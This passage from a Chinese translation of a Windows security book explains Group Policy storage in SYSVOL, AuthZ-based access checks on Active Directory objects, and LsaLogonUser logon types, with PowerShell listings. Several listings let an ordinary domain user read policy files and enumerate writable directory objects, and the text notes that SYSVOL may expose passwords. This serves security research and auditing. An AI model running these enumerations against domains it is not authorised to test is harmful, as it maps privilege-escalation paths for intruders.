> *`Get-ADCentralAccessPolicy`命令与我在第7章中演示的`Get-CentralAccessPolicy`命令不同。前者从Active Directory服务器读取所有策略，而后者仅显示配置为在本地系统上启用的策略。*

然后，我们使用`Get-ADCentralAccessRule`命令获取每个策略规则。在此示例中，只有一个规则。我们显示其名称、用于确定何时启用规则的资源条件，以及DACL，它决定了用户在被应用规则的资源上将获得的访问级别。有关中央访问策略实现的更多信息，请参阅第5章和第7章。

### 组策略

在独立系统上，本地策略结合了LSA策略配置中的信息与定义应用程序可执行操作的多种注册表设置。在域网络中，管理员可以使用*组策略*为整个网络配置策略。加入域的计算机定期下载这些策略（通常默认每90分钟一次）。然后，计算机将这些组策略与任何现有的本地策略设置合并，以定义计算机的整体策略。

图11-6展示了域网络如何配置组策略。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure11-6.webp)

图11-6：组策略的配置

根域和任何组织单位对象都可以包含gpLink属性。*组织单位*是一个目录容器，代表组织中的某种结构。例如，管理员可以为不同办公室创建不同的组织单位，然后为这些组织单位内的计算机应用不同的策略。

gpLink属性包含应用于组织单位的组策略对象所属的域名列表。组策略对象本身并不包含实际的策略设置。相反，该对象包含一个gPCFileSysPath属性，该属性表示指向策略配置文件的文件路径，而该文件包含设置。此文件路径通常指向一个特殊的网络文件共享*SYSVOL*，其中包含配置文件。

应用哪些策略取决于计算机的账户对象存储在目录中的位置。例如，在图11-6中，管理员创建了*Servers*组织单位，然后将*CINNABAR*服务器账户添加到该容器中。该组织单位具有gpLink属性，该属性链接到Servers组策略对象。

然而，该组织单位也位于根域中，而根域有其自己的gpLink属性和分配的策略。当*CINNABAR*服务器更新其组策略时，它将在父目录层次结构中发现所有这些链接的组策略，并使用该信息来下载和应用策略。最具体的策略优先；例如，对于*CINNABAR*，Servers组策略将覆盖默认组策略中的冲突设置。服务器在创建最终策略时将合并任何不冲突的设置。

在代码清单 11-44中，我们查询Active Directory服务器上的组策略对象。




```
❶ PS> Get-ADOrganizationalUnit -Filter * -Properties gpLink |
Format-List Name, LinkedGroupPolicyObjects
Name                     : Domain Controllers
LinkedGroupPolicyObjects : {CN={6AC1786C-016F-11D2-945F-00C04fB984F9},...}

❷ PS> $policy = Get-ADObject -Filter {
    ObjectClass -eq "groupPolicyContainer" 
} -Properties *
PS> $policy | Format-List displayName, gPCFileSysPath
displayName    : Default Domain Policy
gPCFileSysPath : \\mineral.local\sysvol\mineral.local\Policies\{31B2F340-...}

displayName    : Default Domain Controllers Policy
gPCFileSysPath : \\mineral.local\sysvol\mineral.local\Policies\{6AC1786C-...}

displayName    : Default Servers Domain Policy
gPCFileSysPath : \\mineral.local\sysvol\mineral.local\Policies\{6B108F70-...}

❸ PS> ls $policy[0].gPCFileSysPath
Directory: \\mineral.local\sysvol\mineral.local\Policies\{31B2F340-016D-...}

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         3/12/2023  12:56 PM                 Adm
d-----         3/12/2023   1:02 PM                 MACHINE
d-----          4/6/2023   8:18 PM                 USER
-a----          4/6/2023   8:24 PM             22  GPT.INI

❹ PS> $dc_policy = $policy |
Where-Object DisplayName -eq "Default Domain Controllers Policy"
PS> $dc_path = $dc_policy.gPCFileSysPath
PS> Get-Content "$dc_path\MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf" |
Select-String "SeEnableDelegationPrivilege", "SeMachineAccountPrivilege"
❺ SeMachineAccountPrivilege = *S-1-5-11
SeEnableDelegationPrivilege = *S-1-5-32-544
```


*代码清单 11-44：查找组策略对象*

首先，我们使用Get-ADOrganizationalUnit命令查询目录中的组织单位对象，并请求gpLink属性❶。我们显示每个组织单位的名称和组策略对象列表。

我们现在可以从gpLink属性中获取组策略对象的可分辨名称，并手动查找每个对象。相反，让我们使用Get-ADObject PowerShell命令❷简单地搜索所有类为groupPolicyContainer的对象。这向我们展示了每个策略对象的名称，以及*SYSVOL*文件服务器上实际策略存储的路径。

我们还可以列出文件服务器上策略目录的内容❸。根据策略的复杂程度，文件共享可能包含许多不同的文件。组策略可以应用于特定机器，也可以基于每个用户应用，这就是为什么有单独的*MACHINE*和*USER*目录。

我们不再进一步讨论组策略的配置，但我建议在安全研究期间检查文件共享中包含的文件。组策略可以包含与域中计算机和用户配置相关的大量信息。有时，此策略配置包括用户账户的共享密码或私钥材料。由于网络上的任何用户都可以访问*SYSVOL*共享，攻击者可以提取此信息以获得网络上的额外特权。

作为信息泄露的一个小例子，你可以确定哪些安全标识符(Security Identifier, SID)会获得域控制器上的两个特殊特权：`SeMachineAccountPrivilege` 和 `SeEnableDelegationPrivilege`。分配给域控制器的组策略通常将这些特权分配信息存储在 *GptTmpl.inf* 文件中，域中的任何用户都可以访问该文件。（第10章 中讨论的 LSA 域策略远程服务也可以提供此信息，但需要管理员权限。）

在 代码清单 11-44 中，我们检索了默认域控制器策略 ❹，这是我们简单环境中应用的唯一策略。然后，我们使用简单的字符串选择从文件中提取特权。在此示例中，我们找到默认配置：*Authenticated Users* 获得 `SeMachineAccountPrivilege`，而 *BUILTIN\Administrators* 获得 `SeEnableDelegationPrivilege` ❺。

### 工作示例

在本章唯一的工作示例中，我们将逐步讲解一个脚本，该脚本用于检查用户对本地 Active Directory 服务器中所有可查找对象的访问权限。此过程相当复杂，因此我将其分为多个部分。

#### 构建授权上下文

在本章中，我们一直使用 `Get-NtGrantedAccess` 命令来对安全描述符执行访问检查。该命令在测试场景下表现良好，但在检查 Active Directory 服务器中的真实安全描述符时，会引发一个微妙的问题。

该命令使用 `NtAccessCheck` 系统调用，该调用依赖一个 Token 对象来表示用户身份。然而，Token 的组成员身份基于本地系统的 LSA 用户配置，而域控制器不太可能使用相同的组。例如，目录中的许多安全描述符将完全访问权限授予 *BUILTIN\Administrators* 组，但这些本地管理员不一定是域控制器上的管理员。

我们需要一种使用域控制器上的组来执行访问检查的方法。一种选择是在域控制器本身上运行访问检查。然而，这仅在我们对网络拥有完全控制权时才可行，而这是应尽量避免的。第二种选择是手动创建一个包含所需组的 Token，但这仍然需要提升本地特权。最后，我们可以使用自己的访问检查实现，例如我们在第 7 章中构建的那个，但这可能会引入错误行为。

我们还有另一种选择：Windows 提供了 AuthZ（授权）API，其中有一个名为 `AuthZAccessCheck` 的函数，我们可以使用它基于构造的授权上下文（而非 Token）来执行访问检查。该 API 完全在用户模式下运行，并且用户的授权上下文可以包含调用者希望的任何组。如果您不希望启用审计，这些 API 也无需提升特权即可使用。

使用 AuthZ API 而非自定义访问检查实现的一大优势在于，它与内核自身的访问检查实现共享代码，因此其结果应该是正确的。此外，Active Directory 服务器也使用相同的 API 来执行访问检查，因此在提供正确的授权上下文时，其结果应与服务器一致。

我们可以仅基于从域中提取的信息（无需管理员特权）为域用户构建授权上下文。代码清单 11-45 展示了如何构建授权上下文。

```
❶ PS> function Add-Member($Set, $MemberOf) {
    foreach($name in $MemberOf) {
        if ($Set.Add($name)) {
            $group = Get-ADGroup $name -Properties MemberOf
            Add-Member $Set $group.MemberOf
        }
    }
}

❷ PS> function Get-UserGroupMembership($User) {
    $groups = [System.Collections.Generic.HashSet[string]]::new(
        [System.StringComparer]::OrdinalIgnoreCase
    )
  ❸ Add-Member $groups $User.PrimaryGroup
    Add-Member $groups $User.MemberOf

  ❹ $auth_users = Get-ADObject -Filter {
        ObjectClass -eq "foreignSecurityPrincipal" -and Name -eq "S-1-5-11"
    } -Properties memberOf
    Add-Member $groups $auth_users.MemberOf
  ❺ $groups | ForEach-Object {Get-DsObjectSid $_}
}

PS> function Get-AuthContext($username) {
  ❻ $user = Get-ADUser -Identity $username -Properties memberOf, primaryGroup
-ErrorAction Continue
    if ($null -eq $user) {
        $user = Get-ADComputer -Identity $username -Properties memberOf,
primaryGroup
    }
    $sids = Get-UserGroupMembership $user

  ❼ $rm = New-AuthZResourceManager
  ❽ $ctx = New-AuthZContext -ResourceManager $rm -Sid $user.SID.Value
-Flags SkipTokenGroups
  ❾ Add-AuthZSid $ctx -KnownSid World
    Add-AuthZSid $ctx -KnownSid AuthenticatedUsers
    Add-AuthZSid $ctx -Sid $sids
    $rm.Dispose()
    $ctx
}

❿ PS> $ctx = Get-AuthContext "alice"
PS> $ctx.Groups
Name                                       Attributes
----                                       ----------
Everyone                                   Enabled
NT AUTHORITY\Authenticated Users           Enabled
MINERAL\Domain Users                       Enabled
BUILTIN\Users                              Enabled
BUILTIN\Pre-Windows 2000 Compatible Access Enabled
```

*代码清单 11-45：为访问检查构建授权上下文*

在目录中，用户和组对象具有一个 `memberOf` 属性，该属性列出了用户或组所属组对象的可分辨名称。我们可以利用此列表递归检查目录，以查找所有组。这就是 `Add-Member` 函数正在执行的操作 ❶。

然后定义一个函数，从用户对象取得用于本例的组 SID ❷。先收集主组 ❸ 及 memberOf 引用的组，再考虑通过外部安全主体（Foreign Security Principal，FSP）表达的适用成员关系。FSP 是资源域中的外部身份引用，不是被复制到本域的新账户或新组。示例还纳入 Authenticated Users 所代表的认证主体成员关系 ❹；这并不是任何用户对象均无条件具有的普通目录组成员关系。最后将相应的组 DN 转为 SID，加入本例授权上下文 ❺。该示例用于说明构造方法，不能直接视为所有 Windows 认证情形中实际访问令牌的完整计算算法。

接下来，我们构建授权上下文本身。首先查询用户对象 ❻；如果失败，则检查计算机对象并获取该账户所属的 SID 列表。然后，我们创建一个 AuthZ 资源管理器 ❼，正如其名称所示，它用于管理资源。例如，我们可以使用它在上下文之间缓存访问检查结果。

我们使用 `New-AuthZContext` 命令创建授权上下文 ❽。创建上下文时，我们需要指定 `SkipTokenGroups` 标志，以便仅将用户的 SID 添加到上下文中。否则，上下文将包含本地组列表，这违背了在域控制器上收集组的目的。

然后，我们使用 `Add-AuthZSid` 命令将组 SID 添加到上下文中 ❾，确保包含默认的 *World* 和 *Authenticated Users* 组。最后，我们测试这些函数对用户 *alice* 的行为 ❿，打印出该用户在域控制器上所属的域组列表。

远程访问检查协议

AuthZ API 还支持另一种机制，用于在拥有正确组列表的情况下执行访问检查，而无需直接在域控制器上运行代码。域中的计算机（包括域控制器）会暴露一个远程访问检查网络协议，在创建资源管理器时可以连接到该协议。

域中的普通用户无法调用该协议，因为该协议要求调用用户必须是域控制器上 `BUILTIN\Administrators` 或 `BUILTIN\Access Control Assistance Operators` 组的成员，这使其实用性有所降低。然而，您可能在不经意间就是这些组的成员，因此值得尝试连接到该服务并执行访问检查。以下命令创建了一个授权上下文，并连接到 PRIMARYDC 域控制器：

```
PS> $rm = New-AuthZResourceManager -Server PRIMARYDC.mineral.local
PS> $ctx = New-AuthZContext -ResourceManager $rm -Sid (Get-NtSid)
PS> $ctx.User
Name          Attributes
----          ----------
MINERAL\alice None

PS> $ctx.Groups
Name                                 Attributes
----                                 ------------
MINERAL\Domain Users                 Mandatory, EnabledByDefault, Enabled
Everyone                             Mandatory, EnabledByDefault, Enabled
BUILTIN\Access Control Assistance... Mandatory, EnabledByDefault, Enabled
--snip--
```

这些命令可以完全替代 代码清单 11-45。要使用远程访问检查协议，我们通过 `New-AuthZResourceManager` 命令的 `Server` 参数指定域控制器的 DNS 名称。然后，我们使用用户的 SID 创建 AuthZ 上下文。我们无需指定任何标志，因为服务将根据运行远程访问检查协议的服务器（此处为域控制器）来确定组列表。我们可以验证分配的用户和组，以确认其值基于域控制器的本地组分配。

#### 收集对象信息

有了授权上下文，我们就可以开始执行访问检查了。我们将使用 `Get-AuthZGrantedAccess` 命令，其工作方式与 `Get-NtGrantedAccess` 几乎相同，但依赖于我们创建的上下文。首先，我们需要收集要检查对象的相关信息。需要以下详细信息：

- 对象的安全描述符
- 对象 SID（如果存在），用于主体 SID
- 所有架构类，包括辅助类和子类
- 允许的架构属性和关联的属性集
- 适用的控制访问权限和写验证访问权限

代码清单 11-46 实现了 `Get-ObjectInformation` 函数，该函数根据对象的可分辨名称收集这些信息。

```
PS> function Get-ObjectInformation($Name) {
    $schema_class = Get-DsObjectSchemaClass $Name
    $sid = Get-DsObjectSid $Name
    $all_classes = Get-DsSchemaClass $schema_class.Name -Recurse -IncludeAuxiliary
    $attrs = $all_classes.Attributes | Get-DsSchemaAttribute |
Sort Name -Unique
    $infs = Get-DsSchemaClass $schema_class.Name -Inferior
    $rights = $all_classes | ForEach-Object {Get-DsExtendedRight -SchemaClass $_} | 
Sort Name -Unique
    [PSCustomObject]@{
        Name=$Name
        SecurityDescriptor=Get-Win32SecurityDescriptor -Name $Name -Type Ds
        SchemaClass=Get-DsObjectSchemaClass $Name
        Principal=$sid
        Attributes=$attrs
        Inferiors=$infs
        PropertySets=$rights | Where-Object IsPropertySet
        ControlRight=$rights | Where-Object IsControl
        ValidatedWrite=$rights | Where-Object IsValidatedWrite
    }
}
```

*代码清单 11-46：实现 Get-ObjectInformation 函数*

我们可以通过向该函数传递所需对象的可分辨名称来测试它，如 代码清单 11-47 所示。

```
PS> $dn_root = (Get-ADRootDSE).defaultNamingContext
PS> Get-ObjectInformation $dn_root
Name               : DC=mineral,DC=local
SchemaClass        : domainDNS
Principal          : S-1-5-21-146569114-2614008856-3334332795
Attributes         : {adminDescription, adminDisplayName...}
Inferiors          : {device, samServer, ipNetwork, organizationalUnit...}
PropertySets       : {Domain-Other-Parameters, Domain-Password}
ControlRight       : {Add-GUID, Change-PDC, Create-Inbound-Forest-Trust...}
ValidatedWrite     :
SecurityDescriptor : O:BAG:BAD:AI(OA;CIIO;RP;4c164200-20c0-11d0-...
```

*代码清单 11-47：收集对象信息*

在此示例中，我们请求根域对象的信息。您可以缓存返回的关于架构类的大部分信息，因为通常只有安全描述符和对象 SID 会在对象之间变化。但为简单起见，我们将在每次请求时都收集这些信息。

#### 运行访问检查

现在，我们已拥有对对象执行最大访问检查所需的一切。然而，这并非简单地将安全描述符和授权上下文传递给 AuthZ 访问检查 API 就大功告成。我们必须分别处理每种资源类型（如类、属性、控制访问权限和写验证访问权限），以确保捕获最大允许的访问权限。

代码清单 11-48 包含了运行访问检查过程的函数。为简单起见，我们将专注于捕获可能导致对象修改的访问权限。不过，您也可以轻松修改这些函数以捕获读取访问权限。

```
❶ PS> function Test-Access($Ctx, $Obj, $ObjTree, $Access) {
    Get-AuthZGrantedAccess -Context $ctx -ObjectType $ObjTree
-SecurityDescriptor $Obj.SecurityDescriptor -Principal $Obj.Principal
-Access $Access | Where-Object IsSuccess
}

PS> function Get-PropertyObjTree($Obj) {
    $obj_tree = New-ObjectTypeTree $obj.SchemaClass
  ❷ foreach($prop_set in $Obj.PropertySets) {
        Add-ObjectTypeTree $obj_tree $prop_set
    }

  ❸ $fake_set = Add-ObjectTypeTree $obj_tree -PassThru
-ObjectType "771727b1-31b8-4cdf-ae62-4fe39fadf89e"
   foreach($attr in $Obj.Attributes) {
        if (-not $attr.IsPropertySet) {
            Add-ObjectTypeTree $fake_set $attr
        }
    }
    $obj_tree
}

PS> function Get-AccessCheckResult($Ctx, $Name) {
    try {
      ❹ $obj = Get-ObjectInformation $Name
        $access = Test-Access $ctx $obj $obj.SchemaClass "MaximumAllowed" |
        Select-Object -ExpandProperty SpecificGrantedAccess

      ❺ $obj_tree = Get-PropertyObjTree $obj
        $write_attr = Test-Access $ctx $obj $obj_tree "WriteProp"
        $write_sets = $write_attr | Where-Object Level -eq 1 |
Select-Object -ExpandProperty Name
        $write_attr = $write_attr | Where-Object Level -eq 2 |
Select-Object -ExpandProperty Name

      ❻ $obj_tree = New-ObjectTypeTree
-ObjectType "771727b1-31b8-4cdf-ae62-4fe39fadf89e"
        $obj.Inferiors | Add-ObjectTypeTree -Tree $obj_tree

        $create_child = Test-Access $ctx $obj $obj_tree "CreateChild" |
Where-Object Level -eq 1 | Select-Object -ExpandProperty Name
        $delete_child = Test-Access $ctx $obj $obj_tree "DeleteChild" |
Where-Object Level -eq 1 | Select-Object -ExpandProperty Name

      ❼ $control = if ($obj.ControlRight.Count -gt 0) {
            $obj_tree = New-ObjectTypeTree -SchemaObject $obj.SchemaClass
            $obj.ControlRight | Add-ObjectTypeTree $obj_tree
            Test-Access $ctx $obj $obj_tree "ControlAccess" |
Where-Object Level -eq 1 | Select-Object -ExpandProperty Name
        }

      ❽ $write_valid = if ($obj.ValidatedWrite.Count -gt 0) {
            $obj_tree = New-ObjectTypeTree -SchemaObject $obj.SchemaClass
            $obj.ValidatedWrite | Add-ObjectTypeTree $obj_tree
            Test-Access $ctx $obj $obj_tree "Self" |
Where-Object Level -eq 1 | Select-Object -ExpandProperty Name
        }

      ❾ [PSCustomObject]@{
            Name=$Obj.Name
            Access=$access
            WriteAttributes=$write_attr
            WritePropertySets=$write_sets
            CreateChild=$create_child
            DeleteChild=$delete_child
            Control=$control
            WriteValidated=$write_valid
        }
    } catch {
        Write-Error "Error testing $Name - $_"
    }
}
```

*代码清单 11-48：运行对象访问检查*

我们首先定义几个辅助函数。第一个是 `Test-Access`，它基于授权上下文、安全描述符、对象类型树和所需访问掩码 ❶ 来运行访问检查。访问检查会为每个被检查的对象类型返回一个结果列表。我们只对成功授予某些访问权限的结果感兴趣。

下一个辅助函数是 `Get-PropertyObjTree`，它构建用于检查属性集和属性的对象类型树。树的根是对象的架构类标识符。从那里，我们首先填充所有可用的属性集 ❷。然后，我们将所有尚未包含在属性集中的剩余属性添加到一个单独的虚拟集中 ❸。

现在我们可以继续讨论多个访问检查函数。首先，我们根据对象的可分辨名称获取其信息❹。然后，我们获取对象的最大授予访问权限，仅使用对象模式类标识符作为对象类型。这让我们了解用户将获得的基本权限，例如删除对象或修改其安全描述符的能力。

接下来，我们为属性集和属性构建树❺，并使用Test-Access函数运行访问检查。我们只对授予WriteProp访问权限的结果感兴趣（大多数对象允许任何用户读取其属性，因此这些信息不太有趣）。我们将访问检查结果分为可写的属性集和可写的单个属性。

现在，我们通过从模式类标识符构建对象类型树来关注子类❻。即使目录服务器一次只检查一个类，我们也会一次性执行所有检查。我们运行两个访问检查，一个用于CreateChild访问，一个用于DeleteChild访问。

需要注意的一点是，我们使用虚拟标识符作为根对象类型。如果我们改用对象的模式类标识符，授予该类的访问权限将传播到所有子对象，可能导致错误的结果。使用一个不是真实模式类的标识符应该能避免这种情况。

我们对控制访问权限❼和写验证访问权限❽运行类似的访问检查，分别请求ControlAccess和Self。最后，我们将所有结果打包到一个自定义对象中返回给调用者❾。

代码清单 11-49演示了如何为Active Directory对象调用Get-AccessCheckResult函数。




```
PS> $dn = "CN=GRAPHITE,CN=Computers,DC=mineral,DC=local"
PS> $ctx = Get-AuthContext 'alice' ❶
PS> Get-AccessCheckResult $ctx $dn ❷
Name              : CN=GRAPHITE,CN=Computers,DC=mineral,DC=local
Access            : List, ReadProp, ListObject, ControlAccess, ReadControl
WriteAttributes   : {displayName, sAMAccountName, description, accountExpires...}
WritePropertySets : {User-Account-Restrictions, User-Logon}
CreateChild       :
DeleteChild       :
Control           : {Allowed-To-Authenticate, Receive-As, Send-As,...}
WriteValidated    : Validated-SPN

PS> $ctx = Get-AuthContext $dn
PS> Get-AccessCheckResult $ctx $dn ❸
Name              : CN=GRAPHITE,CN=Computers,DC=mineral,DC=local
Access            : CreateChild, DeleteChild, List, ReadProp, ListObject,...
WriteAttributes   : {streetAddress, homePostalAddress, assistant, info...}
WritePropertySets : {Personal-Information, Private-Information}
CreateChild       : {msFVE-RecoveryInformation, ms-net-ieee-80211-...}
DeleteChild       : {msFVE-RecoveryInformation, ms-net-ieee-80211-...}
Control           : User-Change-Password
WriteValidated    : {DS-Validated-Write-Computer, Validated-SPN}
```


*代码清单 11-49：测试Get-AccessCheckResult函数*

在这个例子中，我使用了*GRAPHITE*计算机对象，但你可以将此可分辨名称更改为目录中任何你想检查的对象。我们首先需要获取用户的身份验证上下文（这里为*alice*）❶。该用户创建了*GRAPHITE*对象，因此拥有其他用户没有的特殊访问权限。

接下来，我们运行访问检查并将结果显示到控制台❷。你可以在Access属性中看到ControlAccess已被普遍授予。这意味着*alice*可以使用任何控制访问权限，除非通过ACE明确拒绝（当用户或计算机被标记为“用户无法更改密码”时，拒绝ACE也会生效，阻止用户更改密码的控制访问权限）。

我们可以看到该用户拥有一些可写的属性和属性集，但不能创建或删除任何子对象。此外，我们还看到了授予的控制和写验证访问权限列表。控制访问权限基于顶级授予的访问权限授予，但Validated-SPN访问权限必须被明确授予。

接下来，我们使用计算机账户重复检查❸。如果你将输出与*alice*的输出进行比较，会发现几个差异。首先，用户可以写入的属性和属性集发生了变化。更重要的是，计算机账户可以创建和删除任何子对象。计算机账户还拥有更少的控制访问权限，但更多的写验证访问权限。

你可以使用Get-ADObject命令枚举本地Active Directory服务器中的所有对象，然后将每个可分辨名称传递给Get-AccessCheckResult函数，以枚举整个目录中的可写访问权限。

这结束了我们的工作示例。希望它能让你更好地理解Active Directory服务器访问检查过程的细节。如果你想探索现有的访问检查实现，NtObjectManager模块提供了Get-AccessibleDsObject命令，该命令除了检查写访问外，还检查读访问，并缓存域信息以提高性能。你可以使用它运行对当前用户的Active Directory服务器进行完整递归扫描，命令如代码清单 11-50所示。




```
PS> Get-AccessibleDsObject -NamingContext Default -Recurse
Name      ObjectClass   UserName      Modifiable Controllable
----      -----------   --------      ---------- ------------
domain    domainDNS     MINERAL\alice False      True
Builtin   builtinDomain MINERAL\alice False      False
Computers container     MINERAL\alice False      False
--snip--
```


*代码清单 11-50：执行访问检查*

表格输出指示用户是否可以修改每种类型的对象，例如更改其属性或创建子对象，以及是否已为该对象授予任何控制访问权限。

### 总结

我们以高层视角开启了这漫长的一章，概述了存储在 Active Directory 中的信息，例如域中的用户和组，并通过 PowerShell 使用远程服务器管理工具检查了目录的配置。

随后，我们深入探讨了 Active Directory 服务器，从定义目录结构的架构开始。Active Directory 服务器由分层对象组成，这些对象可以包含称为属性的命名值。每个对象和属性都有一个架构表示，定义了其可包含的内容。

接下来，我们讨论了 Active Directory 服务器如何通过强制性的安全描述符属性来保护对象。我们查看了查询现有对象安全描述符的示例，以及如何为新对象创建安全描述符。我们还了解了如何将安全描述符分配给现有对象。

一旦我们理解了对象的安全描述符如何配置，我们便探索了目录服务器如何确定用户对对象及其属性的访问权限。此访问检查过程使用架构表示中的唯一标识符来构建对象类型树。这些树使访问检查变得精细，能够仅授予用户对特定属性的访问权限，而无需数千个硬编码检查。

Active Directory 配置还包含两种特殊类型的访问权限：控制访问权限和写验证访问权限。这些权限允许用户对对象执行特殊操作，例如更改用户密码；它们还防止用户在没有服务器确认的情况下修改某些属性值。

目录服务的部分操作具有访问检查之外的附加授权规则。例如，SeMachineAccountPrivilege 与计算机账户配额可为适用的账户创建流程提供特定授权路径，但不替代任意目录对象的 DACL。管理员也可通过限定 OU 范围的目录权限委派加入域所需的操作。实际创建和重用行为需符合当前域策略及版本的安全要求。

最后，我们简要概述了域如何通过链接到外部网络文件系统来配置组策略。我们注意到，这种设计可能会将域控制器上用户配置的信息泄露给没有管理访问权限的用户。

我们将在 第14章 讨论 Kerberos 身份验证时，重新回到 Active Directory 的主题。请记住，Windows 域的实际部署可能极其复杂，涉及的安全细节远不止此处所述。如果您想了解更多关于 Active Directory 的功能及其带来的许多安全边缘情况，请查阅 Microsoft 的 Active Directory 技术规范（*MS-ADTS*）。

在下一章中，我们将深入探讨 Windows 上交互式身份验证的实现。这种身份验证允许您登录桌面并使用计算机的用户界面。

## 12. 交互式身份验证

用户在 Windows 中进行身份验证时，通常只需要在登录界面输入凭据，随后便会进入桌面。但在这个看似简单的过程背后，系统需要完成多项工作。交互式身份验证先确认用户身份及本地登录条件，再建立登录会话和访问令牌。凭据用于证明身份，令牌则用于表示系统认可的安全主体及授权属性；两者并非简单的数据格式转换。

Windows 支持多种交互式身份验证类型，以适应不同的使用场景。例如，创建用户交互式桌面时会使用一种登录类型，而用户向网络服务提供凭据时则可能使用另一种登录类型。

本章首先介绍 Windows 如何在用户通过身份验证后创建交互式桌面，随后说明 `LsaLogonUser` API 如何实现这一过程，最后讨论不同登录类型之间的区别及其适用场景。

### 创建用户桌面

用户与 Windows 系统交互最常见的方式，是通过桌面上的图形界面。图 12-1 概述了用户桌面的创建过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure12-1.webp)

图 12-1：交互式桌面创建概述

Windows 启动时，会话管理器（Session Manager）会创建一个控制台会话，具体内容已在第 3 章介绍。在该会话中，系统会启动一个 Winlogon 进程实例。Winlogon 负责收集用户凭据，并在用户通过身份验证后启动相应的用户进程。

随后，Winlogon 启动 LogonUI 以显示登录界面。LogonUI 加载适用的凭据提供程序（Credential Provider），由其展示登录方式并收集、序列化认证数据，再通过登录流程交给 Winlogon❶。凭据提供程序负责用户交互与认证数据准备，不单独决定用户是否有权登录。

接下来，Winlogon 将凭据提交给 LSA 的 `LsaLogonUser` API，以验证其有效性❷。如果用户通过身份验证，API 就会返回一个代表该用户身份的令牌❸。随后，控制台会话会针对该用户进行配置，包括创建窗口站（Window Station）和桌面，并使用用户令牌启动用户初始化进程❹。

LsaLogonUser 接收与所选身份验证包相匹配的认证数据，而非仅支持用户名和密码。Windows 还支持智能卡、PIN 和生物特征等登录方式。凭据提供程序将适用的认证信息序列化，后续登录组件及身份验证包按相应机制处理。例如 PIN 或生物特征可以用于解锁受保护的密钥，并不意味着系统必须将 PIN 或生物特征转换为用户的域密码。

#### 安全注意序列

Windows NT 最初引入了一项称为安全注意序列（Secure Attention Sequence，SAS）的安全功能。用户可以通过按下 Ctrl-Alt-Delete 触发 SAS。该组合键由操作系统处理，普通应用程序无法拦截或阻止。

当用户按下 Ctrl-Alt-Delete 时，系统会通知 Winlogon。Winlogon 随后切换桌面，显示身份验证提示或可用选项。由于应用程序无法阻止 SAS，Windows 可以确保用户始终能够在受系统控制的界面中输入凭据。

较新版本的 Windows 默认不再使用 SAS 作为 LogonUI 的触发方式，但仍可将其配置为登录方式之一。如果用户已经完成身份验证，此时再次按下 Ctrl-Alt-Delete，系统仍会切换到 Winlogon 桌面，并显示相应菜单。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/pg399.webp)

### LsaLogonUser API

前面介绍了 Windows 创建用户桌面的基本过程。现在进一步分析 `LsaLogonUser` API，了解它如何为 Winlogon 以及本地系统中的其他应用程序提供交互式身份验证服务。

调用 `LsaLogonUser` 时，调用者需要提供登录类型、身份验证包标识符，以及该身份验证包能够理解的认证数据。这里的“认证数据”不只指用户名和密码：不同身份验证包可能接收密码验证信息、Kerberos 登录结构、智能卡或其他包专用结构。LSA 不会自行解析所有这些数据，而是将请求交给指定的身份验证包处理。

- **登录类型（Logon Type）**：说明请求属于交互式、服务、网络或其他哪一种登录场景。
- **身份验证包标识符（Authentication Package）**：指定由哪个包处理请求，例如 MSV1_0 或 Kerberos。
- **包专用认证数据（Authentication Information）**：采用相应身份验证包定义的数据结构，内容取决于认证方式。

调用者还必须先取得 LSA 连接句柄。普通调用通常可以通过 `LsaConnectUntrusted` 建立不受信任的连接；需要注册为登录进程时，则使用 `LsaRegisterLogonProcess`，该操作要求调用者具有 `SeTcbPrivilege`。这不意味着每次调用 `LsaLogonUser` 都必须拥有该特权：只有使用子身份验证包、以 `KERB_S4U_LOGON` 请求模拟令牌，或向 `LocalGroups` 参数传入非空值等特定情形才要求 `SeTcbPrivilege`。参见 [Microsoft：LsaLogonUser](https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/nf-ntsecapi-lsalogonuser) 和 [LsaConnectUntrusted](https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/nf-ntsecapi-lsaconnectuntrusted)。

**调用者不需要 `SeCreateTokenPrivilege`。** 第 4 章介绍的 `NtCreateToken` 是内核创建 Token 对象的底层系统调用，它要求发起该系统调用的安全上下文具备 `SeCreateTokenPrivilege`。但普通应用程序调用 `LsaLogonUser` 时，并不是自己直接调用 `NtCreateToken`；LSA/LSASS 在受信任的服务上下文中处理登录请求，并在内部创建登录会话和令牌。因此，必须区分“LSASS 创建令牌所需的内部特权”与“应用程序调用登录 API 所需的权限”。`SeTcbPrivilege` 也只适用于上文列出的特定 LSA 操作，不是每次登录的通用前置条件。

API 使用登录类型（Logon Type）区分不同的身份验证场景。表 12-1 列出了应用程序最常使用的登录类型。

| 登录类型 | 描述 |
| --- | --- |
| 交互式（Interactive） | 用户登录本地桌面并与之交互。 |
| 批处理（Batch） | 用于后台进程，即使没有可用桌面也可以运行。 |
| 服务（Service） | 用于作为系统服务运行的进程。 |
| 网络（Network） | 用于网络客户端身份验证；此登录类型不为后续出站连接保留可复用的密码凭据。 |
| 网络明文（NetworkCleartext） | 在身份验证包中保留用户名和密码，使服务在模拟客户端时可以继续向其他网络服务进行身份验证。 |
| 新凭据（NewCredentials） | 复制调用者的令牌，并为后续网络身份验证指定另一组凭据。 |
| 远程交互式（RemoteInteractive） | 通过远程桌面协议与桌面进行交互。 |
| 解锁（Unlock） | 验证用户凭据，以解除已锁定的桌面。 |

这里的 NetworkCleartext 名称描述的是凭据在本机身份验证上下文中的保留方式，不代表密码必然以明文形式通过网络传输；实际线路保护仍取决于应用协议、TLS 或其他安全通道。解锁是一种特殊登录类型，主要由 Winlogon 用于验证用户在锁屏界面中输入的凭据，应用程序通常不会直接使用它。本章后面还会讨论其他登录类型。

Windows 以可扩展的安全包（Security Package）实现不同身份验证及安全服务。身份验证包（Authentication Package，AP）通过 LSA 的登录接口处理认证数据和登录会话；安全支持提供程序（Security Support Provider，SSP）通过 SSPI 提供网络安全上下文等服务。同一个组件可以同时实现两类接口，此时称为 SSP/AP。因而安全包、SSP 和 AP 的称谓具有联系，但不能在所有上下文中无条件互换。

可以使用 PowerShell 的 `Get-LsaPackage` 命令枚举系统中可用的安全包，如代码清单 12-1 所示。

~~~
